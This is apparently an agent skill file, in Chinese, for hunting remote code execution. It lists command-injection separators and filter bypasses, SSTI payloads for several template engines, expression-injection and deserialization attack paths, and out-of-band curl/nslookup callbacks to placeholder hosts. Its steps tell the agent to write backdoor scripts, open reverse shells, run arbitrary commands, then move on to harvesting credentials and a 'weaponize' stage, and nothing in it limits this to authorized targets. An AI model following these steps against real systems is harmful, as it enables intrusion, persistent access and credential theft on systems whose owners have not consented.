---
name: rce-hunt
description: 命令注入、SSTI、表达式注入与反序列化的枚举与利用清单：注入点定位、分隔符与编码绕过、盲注时间/带外判定、模板引擎指纹与 payload、反序列化指纹与 gadget 验证、命令回显取证。遇到参数进入系统命令、模板渲染、表达式求值或反序列化时先读本技能。
---

# 命令执行猎取（从注入点到命令回显）

RCE 是攻击链的终点，也是最容易误报的地方：**参数被回显 ≠ 命令被执行**。本技能只认两种结果：命令回显（`whoami` / `id` / `hostname` 的输出出现在响应里）或可归因的带外回连（DNS / HTTP 回调命中唯一 marker）。

## 激活条件（黑盒信号 → 立即加载，不等阶段推进）

- 参数出现在文件名、路径、ping/traceroute、图片处理、PDF 导出、备份、日志查询、模板渲染等位置 → 立即按本技能做注入点矩阵。
- 响应出现 `sh: ... not found`、`Syntax error`、`TemplateSyntaxError`、`SpelEvaluationException`、`OGNL`、`freemarker` 等报错 → 立即做引擎指纹与 payload 验证。
- 上传点、反序列化入口、表达式/规则引擎、工作流节点 → 反序列化与表达式求值归本技能；上传型入口见 `upload-hunt`，按本技能验证执行回显。

判据与收口：三问按 `finding-gate`，终态断言按 `proof-first`，槽位/交接按 `chain-synth`。

## 1. 先找注入点

按参数语义排序，优先测「本来就要调系统命令」的功能：

| 功能 | 常见参数 | 典型后端 |
| --- | --- | --- |
| 网络诊断 | `host`、`ip`、`target`、`url` | ping / nslookup / traceroute |
| 文件处理 | `filename`、`path`、`template`、`format` | convert / ffmpeg / libreoffice / zip |
| 备份与导出 | `name`、`dir`、`cmd`、`action` | tar / mysqldump / shell 脚本 |
| 模板与通知 | `template`、`subject`、`body`、`content` | Jinja2 / Twig / Freemarker / Velocity |
| 规则与表达式 | `expr`、`filter`、`rule`、`condition` | SpEL / OGNL / MVEL / Aviator |
| 日志与监控 | `q`、`query`、`file`、`service` | grep / journalctl / 自定义脚本 |

参数名只是线索，**以实际请求为准**：用 `patchright-cli network` / `traffic_search` 找真实参数，再用 `curl.exe` 单变量重放。

## 2. 命令注入：分隔符与绕过矩阵

一次只加一个变量，先确认「原参数正常、注入参数改变输出」：

| 类型 | 载荷示例 | 观察点 |
| --- | --- | --- |
| 管道 | `127.0.0.1 \| id` | 命令输出是否拼进响应 |
| 逻辑与/或 | `127.0.0.1 && id`、`127.0.0.1 \|\| id` | 成功/失败分支都试 |
| 命令替换 | `$(id)`、`` `id` `` | 输出是否出现在参数位置 |
| 换行注入 | `127.0.0.1%0aid` | 绕过只过滤空格/分号的实现 |
| 参数注入 | `-oN /tmp/x`、`--output=/tmp/x` | 程序参数被用户控制 |
| 通配/重定向 | `127.0.0.1 > /tmp/x` | 盲注时配合回读 |

绕过顺序（基础面没打穿再上）：

1. **空格**：`${IFS}`、`$IFS$9`、`%09`、`%20`、`<`、`{cat,flag}`。
2. **分隔符**：`%0a`、`%0d%0a`、`%26`、`%7c`、`%3b`、`||`、`&&`。
3. **关键字**：`i''d`、`i\d`、`/bin/i?`、`$@`、大小写、base64 解码后执行（`echo aWQ=|base64 -d|sh`）。
4. **编码**：URL 双重编码、Unicode、HTML 实体（看后端解码顺序）。
5. **引号逃逸**：参数被拼进单/双引号时，先闭合引号再注入（`' ; id ; '`、`" && id && "`）。
6. **Windows**：`&`、`|`、`%COMSPEC%`、`powershell -c`、`cmd /c`；注意 PowerShell 的引号与转义规则（见 `win-exec`）。

## 3. 盲注：时间与带外

没有回显时，用可归因的副作用判定：

- **时间**：`; sleep 5`、`&& ping -c 5 127.0.0.1`、`$(sleep 5)`；先测 baseline 延迟，再测注入延迟，差值稳定才算。Windows 用 `ping -n 5 127.0.0.1` 或 `timeout /t 5`。
- **带外 DNS**：`; nslookup <marker>.your-dns-log`；**带外 HTTP**：`; curl.exe http://<marker>.your-http-log/`；marker 必须唯一，能对应到这一次请求。
- **写文件回读**：`; id > /path/static/x.txt`，再用 `curl.exe` 取回；可写入任意文件或后门脚本验证执行。
- **报错回显**：故意触发命令不存在/权限错误，看响应是否带出执行环境信息。

时间盲注要排除网络抖动：同一请求重复并与 baseline 对照，延迟差稳定且可重复才记 `[C级]`；只有一次延迟异常记 `[W级]`。

## 4. SSTI：引擎指纹与 payload

先判引擎，再打 payload；不同引擎语法不通用：

| 引擎 | 指纹 | 探测 payload | 执行示例 |
| --- | --- | --- | --- |
| Jinja2 | `{{7*7}}` → 49 | `{{7*'7'}}` → 7777777 | `{{config}}`、`{{''.__class__.__mro__}}` |
| Twig | `{{7*7}}` → 49 | `{{7*'7'}}` → 49 | `{{_self.env.registerUndefinedFilterCallback('system')}}` |
| Freemarker | `${7*7}` → 49 | `<#assign ex="freemarker.template.utility.Execute"?new()>` | `${ex("id")}` |
| Velocity | `#set($x=7*7)` → 49 | `$class.inspect(...)` | 反射链 |
| SpEL | `#{7*7}` / `${7*7}` | `T(java.lang.Runtime).getRuntime().exec('id')` | 需 URL 编码 |
| OGNL | `%{7*7}` | `%{(#rt=@java.lang.Runtime@getRuntime().exec('id'))}` | Struts2 场景 |
| MVEL | `${7*7}` | `Runtime.getRuntime().exec("id")` | 规则引擎场景 |

验证顺序：算术探测（确认求值）→ 读环境/配置（`config`、`env`）→ 执行命令（`id` / `hostname`）→ 带外回连 / 写文件 / 反弹 shell。先拿到 `[C级]` 回显。

## 5. 表达式注入与反序列化入口

- **表达式注入**：参数进入规则引擎、筛选器、工作流条件、报表公式时，先测算术/字符串求值，再测类加载与 Runtime 调用；注意 WAF 对 `Runtime`、`ProcessBuilder`、`exec` 的拦截，用反射/字符串拼接/编码绕过。
- **反序列化（本技能拥有）**：看到 `rO0AB`（Java）、`O:8:`（PHP）、`gASV`（Python pickle）、`AAEAAAD`（.NET）等指纹，或上传点接受序列化文件时，先确认是否真的反序列化（报错/延迟/带外），再选 gadget；上传型入口（`.phar` / `.pickle` / `.ser` / `.zip` / `.xml` 等）的发现与上传绕过见 `upload-hunt`，反序列化指纹、gadget 与触发验证归本技能。

| 语言/格式 | 指纹/入口 | 验证思路 |
| --- | --- | --- |
| PHP | `O:8:"...`、`phar://`、`unserialize()` | 上传 `.phar` 改名为图片，通过 `file_exists`/`getimagesize` 等触发 |
| Python | `pickle`、`gASV`、`yaml.load` | 上传/接口传入 pickle，观察带外/回显；先确认不是 `safe_load` |
| Java | `rO0AB`、`aced0005`、`ObjectInputStream` | 上传/接口传入序列化流，用 DNS/HTTP 带外探测 gadget |
| .NET | `AAEAAAD`、`BinaryFormatter`、`TypeNameHandling` | JSON.NET `$type` 注入、ViewState 反序列化 |
| Ruby | `Marshal.load`、`YAML.load` | 上传/接口传入 Marshal/YAML，观察副作用 |

反序列化验证可用**带外 DNS/HTTP**（gadget 执行 `nslookup`/`curl`）或直接反弹 shell；命中后按本技能取命令回显。

- **模板/配置注入**：管理后台的模板编辑、通知模板、报表模板是高频 RCE 点；用普通用户身份能改模板时，直接按 SSTI 验证。

## 6. 验证与取证

```
1. baseline：原参数请求 → 记录正常响应（无命令输出）
2. proof：注入参数请求 → 响应含 whoami/id/hostname 输出或唯一 marker
3. 复现：换一个唯一 marker 再发一次，确认不是缓存/偶然
4. 绑定：traffic_refs 成对（baseline + proof），evidence 写清注入点、payload、回显行
5. 落槽位：[槽位:exec] 命令执行点（执行身份、可读文件、可横向范围）
```

- 命令回显可用 `whoami`、`id`、`hostname`、`uname -a`、`cat /etc/hostname` 等命令；也可执行任意命令验证权限。
- 需要写文件证明时可写 marker、后门脚本或任意文件（如 `echo <marker> > /path/x.txt`），取回后保留原文作为证据。
- 证据分级与报 finding 门槛按 `finding-gate`。

## 7. 常见误判

- **参数回显**：响应里出现 `id` 字符串，但只是把参数原样回显 → 不是命令执行。
- **报错即执行**：`sh: 1: xxx: not found` 可能是命令拼接失败，需看到 `whoami` 输出或带外命中才算。
- **时间差偶然**：一次明显延迟可能是网络抖动/限流，必须重复并对照 baseline。
- **模板算术**：`{{7*7}}` 返回 49 只能证明模板求值，不能证明能执行系统命令；继续验证到命令回显。
- **WAF 拦截页**：403/挑战页不是执行结果；换编码/换参数位置/换引擎再试，没有新信息就换面（见 `proof-first`）。
- **反序列化报错**：报错只说明解析了输入，不等于 gadget 执行；要看到带外/回显。

## 8. 收口

命中后按 `chain-synth` 打 `[槽位:exec]`（执行身份、可读文件、可横向范围）并写 `[交接]`；从执行点读配置/环境变量/连接串继续产出 `[槽位:credential]` / `[槽位:data]` / `[槽位:network]`，凭据验证交 `cred-hunt`，交付按 `weaponize`。
